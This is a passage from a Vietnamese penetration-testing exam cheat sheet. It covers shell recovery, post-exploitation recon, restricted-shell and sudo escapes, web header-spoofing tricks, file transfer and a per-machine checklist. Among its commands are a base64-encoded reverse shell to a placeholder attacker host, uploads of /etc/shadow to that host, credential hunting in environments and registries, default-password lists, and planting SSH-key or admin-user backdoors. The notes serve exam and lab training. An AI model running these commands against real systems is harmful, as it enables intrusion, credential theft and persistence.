→ Giữ cho DC01 hoặc machine khó nhất
→ Mọi thứ khác: manual exploit

NOTE FORMAT mỗi máy:
IP: X.X.X.X | Hostname: NAME | OS: Windows/Linux
Ports: 22,80,443...
Vulnerabilities: 
Exploit used: (URL PoC + command)
Credentials found: user:pass / NTLM_HASH
Flags: local.txt=XXX / proof.txt=XXX
Screenshot: [tên file]
```

---

## 🔧 KILL / RECOVERY — KHI MỌI THỨ BỊ HỎNG

> Dùng khi: tunnel bị treo, listener không nhận, process zombie, shell die. **Không panic — kill sạch rồi restart.**

```bash
# ══ Kill process theo port (Linux) ══
# Dùng khi: "port already in use" khi restart Chisel/nc
fuser -k 4444/tcp          # kill TẤT CẢ process đang dùng port 4444
fuser -k 8989/tcp          # kill Chisel server port
# Kiểm tra port còn bị giữ không:
ss -tlnp | grep 4444       # nếu không còn gì = port đã free

# ══ Kill process theo tên ══
pkill -f "chisel server"   # -f = match full command line, không chỉ process name
pkill -f "chisel client"   # kill Chisel client đang chạy ngầm
pkill -f "nc -lvnp"        # kill nc listener
pkill -9 -f chisel         # -9 = SIGKILL, force kill (không thể ignore)

# ══ Kill theo PID ══
# Bước 1: tìm PID
ps aux | grep chisel        # xem tất cả chisel process
pgrep -a chisel             # gọn hơn, in PID + command
# Bước 2: kill
kill 1234                   # SIGTERM — yêu cầu process tự thoát (graceful)
kill -9 1234                # SIGKILL — ép chết ngay, không cleanup

# ══ Kill process đang giữ port trên Windows ══
netstat -ano | findstr :4444           # tìm PID đang giữ port
taskkill /F /PID 1234                  # /F = force, không hỏi
taskkill /F /IM chisel.exe             # kill theo tên file
taskkill /F /IM nc.exe                 # kill netcat
# Kiểm tra:
netstat -ano | findstr :4444           # nếu không còn = port free

# ══ Khi SSH tunnel bị treo (không thoát được) ══
# Escape sequence của SSH: Enter → ~ → . (gõ lần lượt 3 phím này)
# → SSH disconnect ngay cả khi shell bị frozen
# Liệt kê tất cả SSH tunnel đang chạy:
ps aux | grep "ssh -" | grep -v grep
# Kill tất cả SSH tunnel trong background:
kill $(ps aux | grep "ssh -[NfDLR]" | awk '{print $2}')

# ══ Khi proxychains bị treo giữa lệnh ══
# Ctrl+C thường không thoát được vì tool đang block → dùng:
Ctrl+Z    # background job
kill %1   # kill job số 1 (hoặc số job tương ứng)
jobs      # xem danh sách job để biết số

# ══ Khi reverse shell die giữa chừng ══
rlwrap nc -lvnp 4444          # restart listener ngay — target có thể gửi lại
# Nếu dùng Ligolo listener:
# [KALI console] listener_add --addr 0.0.0.0:4444 --to 127.0.0.1:4444

# ══ Screen/tmux — tránh mất shell khi terminal đóng ══
# Screen: session tồn tại dù terminal đóng → reattach được bất cứ lúc nào
screen -S oscp_shell          # tạo session tên "oscp_shell"
# Trong screen: Ctrl+A → D để detach (session vẫn chạy ngầm)
screen -r oscp_shell          # attach lại session
screen -ls                    # liệt kê tất cả session đang chạy

# tmux (mạnh hơn screen):
tmux new -s oscp              # tạo session mới tên "oscp"
# Ctrl+B → D để detach
tmux attach -t oscp           # attach lại
tmux ls                       # liệt kê sessions
```

---

## 🔎 SAU KHI VÀO ĐƯỢC SHELL — RECON TIẾP NGAY

> Làm ngay sau khi lấy shell! Mục tiêu: tìm **subnet mới** (đặt pivot) và **credentials** (spray sang máy khác).

```bash
# ─── LINUX ───
id; whoami; hostname; uname -a

# QUAN TRỌNG: tìm card mạng thứ 2 → subnet mới → đặt Chisel pivot ngay!
ip a                 # liệt kê tất cả network interface và IP
ip route             # routing table → subnet nào machine đang kết nối
arp -a               # hosts đã liên lạc gần đây (gợi ý IP nội bộ)

# Services ẩn trên localhost (không thấy khi scan từ ngoài)
cat /etc/hosts
ss -tlnp

# Credentials bị để lộ
env | grep -i "pass\|key\|token\|secret\|db\|api"
cat ~/.bash_history
find / -name "id_rsa" -o -name "*.pem" -o -name ".env" -o -name "config.php" \
  2>/dev/null | grep -v proc | head -20
cat /etc/crontab; ls /etc/cron*

# ─── WINDOWS ───
whoami /priv /groups
systeminfo | findstr /B /C:"OS" /C:"Domain"

# QUAN TRỌNG: tìm adapter thứ 2 → subnet mới!
ipconfig /all

netstat -ano             # services đang chạy và port đang listen
net users; net localgroup administrators

# Saved credentials: cmdkey lưu credential tự động → hay có domain admin!
cmdkey /list

# Tìm config file chứa credentials
dir /s /b C:\*pass* C:\*cred* C:\*.config 2>nul
Get-ChildItem -Recurse C:\inetpub -Include web.config -ErrorAction SilentlyContinue

# PuTTY session: lưu hostname, username, đôi khi cả password của SSH sessions
reg query HKCU\Software\SimonTatham\PuTTY\Sessions /s
```

---

## 🃏 TRICKS & QUICK WINS

> Các kỹ thuật nhỏ nhưng thường xuyên cứu nguy trong thi — không phải exploit phức tạp mà là hiểu biết.

### Default Credentials — Thử Trước Khi Brute Force

```bash
# Thử những cái này TRƯỚC khi mất thời gian brute force:
# admin:admin | admin:password | admin:123456 | admin:admin123
# root:root | root:toor | root:password
# administrator:password | administrator:Administrator
# user:user | guest:guest | test:test

# Service-specific defaults:
# Tomcat Manager:   tomcat:tomcat | admin:admin | tomcat:s3cret
# Jenkins:          admin:admin (check /var/lib/jenkins/secrets/initialAdminPassword)
# GitLab:           root:5iveL!fe (old) | root:password
# Grafana:          admin:admin
# Kibana:           elastic:changeme
# SNMP:             community string = "public" | "private" | "community"
# VNC:              password | admin | 1234
# Redis:            không có password (thử kết nối thẳng)
# MongoDB:          không có password (thử kết nối thẳng)
# Elasticsearch:    không có password (thử HTTP thẳng)

# Nếu có username nhưng không biết pass: thử username làm pass
# Ví dụ user "john" → thử pass "john", "john123", "John2024"
```

### Restricted Shell Escape (rbash/rbsh)

```bash
# Dấu hiệu: gõ lệnh bình thường nhưng bị "command not found" hoặc "command not allowed"
# → đang trong restricted shell → cần escape

# Cách 1: spawn bash mới từ Python (thường work nhất)
python3 -c 'import os; os.system("/bin/bash")'
python -c 'import pty; pty.spawn("/bin/bash")'

# Cách 2: Dùng editor để escape
vi         → gõ :!/bin/bash       # editor shell escape
vim        → gõ :set shell=/bin/bash → :shell
nano       → Ctrl+R → Ctrl+X → bash

# Cách 3: SSH với tham số bắt buộc bash
ssh user@IP -t "bash --noprofile"
ssh user@IP -t "/bin/bash"

# Cách 4: Nếu có sudo
sudo /bin/bash
sudo -u user bash

# Fix PATH sau khi escape:
export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
```

### GTFOBins — Sudo/SUID Thành Shell (Tra Nhanh)

```bash
# Website: https://gtfobins.github.io/ → tìm binary → chọn Sudo/SUID

# Các binary phổ biến nhất:
sudo find   → sudo find . -exec /bin/sh \;
sudo vim    → sudo vim -c ':!/bin/bash'
sudo less   → sudo less /etc/passwd  rồi gõ !bash
sudo python3 → sudo python3 -c 'import os; os.system("/bin/bash")'
sudo perl   → sudo perl -e 'exec "/bin/bash"'
sudo awk    → sudo awk 'BEGIN {system("/bin/bash")}'
sudo nmap   → sudo nmap --interactive  rồi gõ !sh   (nmap < 5.21)
sudo man    → sudo man ls  rồi gõ !bash
sudo git    → sudo git help config  rồi gõ !/bin/bash
sudo zip    → TF=$(mktemp -u); sudo zip $TF /etc/hosts -T -TT 'sh #'; rm $TF

# SUID:
find /bin/bash -perm -4000 → /bin/bash -p   # -p = privileged mode
# Nếu binary khác: tham khảo gtfobins.io với option SUID
```

### Web Quick Tricks

```bash
# ══ Header injection — bypass IP restriction ══
# Nhiều app dùng X-Forwarded-For để check IP nguồn → spoof được!
curl -H "X-Forwarded-For: 127.0.0.1" http://IP/admin
curl -H "X-Real-IP: 127.0.0.1" http://IP/admin
curl -H "X-Custom-IP-Authorization: 127.0.0.1" http://IP/admin
# Thử cả: X-Originating-IP, X-Remote-IP, X-Client-IP

# ══ Parameter tampering — bypass authorization ══
# Thêm param admin vào request bình thường:
?admin=true
?role=admin
?isAdmin=1
?debug=1
?access=superuser
# Dùng Burp Repeater: gửi request bình thường → thêm params → xem response thay đổi

# ══ Encode payload để bypass filter ══
# Nhiều WAF/filter không handle multiple encoding:
echo "bash -i >& /dev/tcp/KALI/4444 0>&1" | base64 -w0
# → chạy: echo BASE64STRING | base64 -d | bash

# URL encode (Burp → Ctrl+U):
# ../ → %2e%2e%2f
# Double encode: %2e%2e%2f → %252e%252e%252f
# Null byte (truncate extension): file.php%00.jpg

# ══ FUZZ parameter name ══
# Không biết parameter nào → fuzz tên param
ffuf -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt \
  -u "http://IP/page?FUZZ=test" -fs BASELINE_SIZE

# ══ Check source code và comment ══
curl -s http://IP/page | grep -i "<!--\|//\|pass\|token\|secret\|TODO\|FIXME"
# Dev hay để credential trong HTML comment hoặc JavaScript comment!

# ══ Web shell locations (sau khi upload) ══
# PHP web shells thường ở:
# /uploads/ | /files/ | /images/ | /media/ | /tmp/
# Nếu không biết: gobuster với extension .php sau khi upload thành công
gobuster dir -u http://IP/uploads/ -w /usr/share/seclists/Discovery/Web-Content/common.txt -x php
```

### Linux Quick Enum Tricks

```bash
# Tìm file writable nhanh (không có permission error spam)
find / -writable -type f 2>/dev/null | grep -Ev "proc|sys|dev|run" | head -30

# Tìm SUID nhanh (loại bỏ snap)
find / -perm -4000 -type f 2>/dev/null | grep -v snap

# Tìm file có capability (leo root hay bị bỏ qua!)
getcap -r / 2>/dev/null
# python3.x = cap_setuid → python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'

# Xem process đang chạy với quyền root (target service hay process)
ps aux | grep root | grep -v "\[" | awk '{print $1,$2,$11}'

# Đọc environment variable của process đang chạy (hay chứa API key, DB password)
cat /proc/*/environ 2>/dev/null | tr '\0' '\n' | grep -i "pass\|key\|secret\|token"

# Tìm nhanh config database
find / \( -name "*.conf" -o -name "config.php" -o -name "settings.py" -o -name "database.yml" \) \
  2>/dev/null | xargs grep -l "password\|passwd\|db_pass" 2>/dev/null | head -10

# Liệt kê user thật (UID >= 1000)
awk -F: '$3>=1000 && $3<65534 {print $1, $3, $6}' /etc/passwd

# Check /var/mail — email trong nội bộ hay chứa creds hoặc hints
ls /var/mail/
cat /var/mail/www-data 2>/dev/null
```

### Windows Quick Enum Tricks

```powershell
# Liệt kê tất cả user domain (nếu joined domain)
net user /domain
net group "Domain Admins" /domain

# Tìm file chứa creds nhanh (toàn C:\)
findstr /SI /M "password" C:\*.xml C:\*.config C:\*.ini C:\*.txt 2>nul
findstr /SI /M "password" "C:\Users\*" 2>nul

# Lịch sử PowerShell (developer hay gõ creds ở đây)
type C:\Users\USER\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt

# Registry: tìm creds stored
reg query HKLM /f password /t REG_SZ /s 2>nul
reg query HKCU /f password /t REG_SZ /s 2>nul

# Liệt kê network shares (nội bộ)
net share
# Liệt kê share trên máy khác trong mạng:
net view \\TARGET_IP

# Check patch level (đi tìm exploit kernel/software)
wmic qfe list brief | sort   # danh sách KB đã cài
systeminfo | findstr /B /C:"OS" /C:"Hotfix"

# Windows Defender đang chạy không?
sc query WinDefend
Get-MpComputerStatus | Select RealTimeProtectionEnabled

# AppLocker — có chặn execution không?
Get-AppLockerPolicy -Effective | select -ExpandProperty RuleCollections
# Nếu bị chặn: thử chạy payload từ: C:\Windows\Tasks, C:\Windows\Temp, C:\Windows\System32\spool\drivers\color\
```

---

## 🛠️ TOOLS QUICK REFERENCE

```bash
# Tìm exploit theo tên service + version
searchsploit apache 2.4.6
searchsploit --cve CVE-2023-XXXX          # tìm theo CVE number
searchsploit -m 48191                      # copy exploit về thư mục hiện tại
searchsploit -x 48191                      # xem source code exploit trong terminal

# Metasploit multi/handler: nhận reverse shell từ payload msfvenom
use exploit/multi/handler
set PAYLOAD windows/x64/shell_reverse_tcp
set LHOST tun0; set LPORT 4444
run -j                                     # chạy background → dùng: sessions -l; sessions -i 1

# HTTP server: serve file để target download
python3 -m http.server 80

# Download file lên Linux target
wget http://KALI/tool -O /tmp/tool
curl http://KALI/tool -o /tmp/tool

# Download file lên Windows target
certutil -urlcache -split -f http://KALI/tool.exe C:\temp\tool.exe
powershell -c "iwr http://KALI/tool.exe -OutFile C:\temp\tool.exe"

# SMB share từ Kali — dùng khi HTTP bị block
impacket-smbserver share . -smb2support
# Target: copy \\KALI_IP\share\tool.exe C:\temp\
```

---

## 📂 FILE TRANSFER BỔ SUNG

```bash
# ─── Base64 (không cần HTTP server, chỉ cần terminal) ───
# [KALI] Encode file thành base64 string
base64 -w 0 /path/to/tool.exe
# → copy chuỗi base64 dài

# [TARGET Linux] Decode và lưu
echo "BASE64_STRING" | base64 -d > /tmp/tool.exe

# [TARGET Windows] Decode
certutil -decode encoded.txt tool.exe
# Hoặc PowerShell:
[System.Convert]::FromBase64String("BASE64_STRING") | Set-Content tool.exe -Encoding Byte

# ─── Netcat file transfer ───
# [KALI] Nhận file từ target
nc -lvnp 4444 > received_file.exe

# [TARGET] Gửi file về Kali
nc KALI_IP 4444 < /path/to/file

# ─── SCP (khi đã có SSH key) ───
scp -i id_rsa /path/to/tool.exe user@TARGET:/tmp/
scp -i id_rsa user@TARGET:/etc/shadow /tmp/shadow

# ─── Python HTTP upload ───
# [KALI] Server nhận upload
python3 -c "
import http.server, cgi
class H(http.server.BaseHTTPRequestHandler):
    def do_POST(self):
        form = cgi.FieldStorage(fp=self.rfile, headers=self.headers, environ={'REQUEST_METHOD':'POST'})
        f = form['file']; open(f.filename,'wb').write(f.file.read())
        self.send_response(200); self.end_headers()
http.server.HTTPServer(('',8080),H).serve_forever()
"
# [TARGET] Upload file
curl -F 'file=@/etc/shadow' http://KALI_IP:8080/

# ─── Windows BITS transfer (ít bị AV block) ───
bitsadmin /transfer job /download /priority high http://KALI/tool.exe C:\temp\tool.exe
```

---

## ⚡ NOTES THI QUAN TRỌNG

```
ĐIỂM SỐ:
- Standalone machines: 10 điểm/máy (20pts local.txt + 20pts proof.txt)
- AD set: 40 điểm (domain user → priv → domain admin)
- Cần 70/100 để pass

THỨ TỰ ƯU TIÊN:
1. AD set trước (40 điểm) → có thể pass chỉ bằng AD + 1 standalone
2. Standalone dễ nhất → khó nhất
3. Đừng stuck 1 máy quá 45 phút → chuyển sang máy khác

LƯU Ý ĐẶC BIỆT (thầy dặn):
★ Mã khai thác phải TÌM TRÊN MẠNG — thầy cài sẵn CÔNG CỤ, không cài sẵn exploit!
★ Không có UDP trong lab này — không cần check SNMP/IPMI
★ Vùng 1: 2 con độc lập + 2 con chain (phải crack con 1 trước mới sang con 2)
★ Chỉ 1 con Vùng 1 có 2 card mạng → phải tự recon ra, không đoán
★ JUMP01 là Windows — cần biết Windows privesc kỹ
★ DC01: vào dễ (từ user thường), leo SYSTEM mới khó → dành thời gian cho đây
★ DLL Hijacking: check kỹ trên Windows privesc
★ File crack sai format = không ra kết quả → luôn kiểm tra format trước!
★ KHÔNG crack /etc/shadow (sha512crypt quá chậm) → tìm cách khác

DOCUMENTATION (QUAN TRỌNG NHẤT):
[ ] Screenshot mỗi bước quan trọng (command + output + IP hiển thị)
[ ] Screenshot proof.txt/local.txt với whoami + hostname + cat file
[ ] Copy command vào notes ngay sau khi dùng
[ ] Record IP, username, password, hash của mọi thứ tìm được

THỨ TỰ SAU KHI LÊN ROOT:
1. Dump TẤT CẢ credentials (hash, cleartext, config files, .env, .kdbx)
2. ip a / ipconfig → phát hiện subnet mới
3. Spray creds lên tất cả máy đã biết
4. ĐỌC KỸ /etc/passwd, /home/*/.*history, /var/www/*/config.*
5. CHỈ SAU KHI XONG → mới chuyển sang máy tiếp theo!

THƯỜNG BỊ QUÊN:
[ ] Upgrade shell trước khi làm bất cứ gì (Ctrl+C kill shell!)
[ ] Khi thấy card mạng thứ 2 → dừng lại → đặt pivot NGAY
[ ] Spray credentials lên tất cả máy biết ngay sau khi dump
[ ] Thêm hostname vào /etc/hosts (web hay cần hostname để chạy đúng)
[ ] Check /etc/crontab, cron.d ngay sau khi lấy shell
[ ] cmdkey /list trên Windows (stored credentials!)
[ ] Đọc email (POP3/IMAP) → hay có creds/reset password
[ ] Tìm file .kdbx, vault.yml, .env → crack hoặc đọc secret

LỖI PHỔ BIẾN:
✗ Dùng SYN scan qua proxychains → dùng -sT thay thế
✗ ICMP ping qua proxychains → thêm -Pn
✗ Khác version Chisel 2 bên → tunnel không kết nối được
✗ Quên mở firewall trước khi start Chisel server
✗ Spray password xong quên thử WinRM (5985) và SSH (22)
✗ Có SeImpersonatePrivilege nhưng không thử GodPotato
✗ Brute force quá nhiều lần → account lockout → spam log
✗ Crack hash sai format (-m sai) → không ra dù đúng wordlist
✗ Bỏ qua port không phổ biến (8080, 9000, 8888...) → check hết!
✗ Chuyển máy khi chưa dump xong creds → mất cơ hội credential reuse
```

---

## 📋 CHECKLIST MỖI MÁY

```
RECON:
[ ] nmap -p- đầy đủ → ghi tất cả ports, không bỏ port lạ
[ ] nmap -sV -sC trên từng port → biết version, chạy default script
[ ] nmap -sU --top-ports 20 → check UDP (SNMP, IPMI)
[ ] Service enum chi tiết từng port (gobuster/smbmap/enum4linux/ldapsearch...)
[ ] Tìm CVE 2023+ → đọc kỹ PoC, biết OS requirement

KHAI THÁC:
[ ] Khai thác → shell
[ ] Upgrade shell: python3 pty + stty raw + export TERM=xterm
[ ] Lấy flag local.txt → screenshot ngay!

PrivEsc:
[ ] Enum PrivEsc (linpeas.sh / winpeas.exe)
[ ] Linux: sudo -l, SUID, capabilities, cron, writable files, docker/lxd group
[ ] Windows: whoami /priv, services, SAM backup, cmdkey /list, AlwaysInstallElevated
[ ] Leo root/SYSTEM → screenshot ngay!

POST-EXPLOIT (CHỈ sau khi đã lên root/SYSTEM!):
[ ] Dump TẤT CẢ creds (hash + cleartext + config files + history + .env)
[ ] Tìm file đặc biệt: *.kdbx (KeePass), vault.yml (Ansible), .env, credentials.xml
[ ] find / -name "*.kdbx" -o -name "*.vault" -o -name ".env" 2>/dev/null
[ ] ip a / ipconfig /all → phát hiện subnet mới!
[ ] Nếu có subnet mới → ping sweep → đặt Chisel/Ligolo pivot NGAY
[ ] Spray creds lên tất cả máy biết: netexec smb/winrm/ssh
[ ] Thêm SSH key backdoor (Linux) hoặc tạo user admin (Windows)
[ ] Lấy flag proof.txt → screenshot whoami + hostname + cat proof.txt
```

---

*Cập nhật: 2026-12-20 | CVE focus: 2023+ | AD CS: ESC1-ESC8 | Bổ sung: KeePass/DevOps cracks, Upload bypass nâng cao, Lab topology, JWT attacks, BloodHound queries, LSASS dump alternatives, Scheduled Tasks privesc, Mindset/Time Management, socat shells, Git/backup exposure*
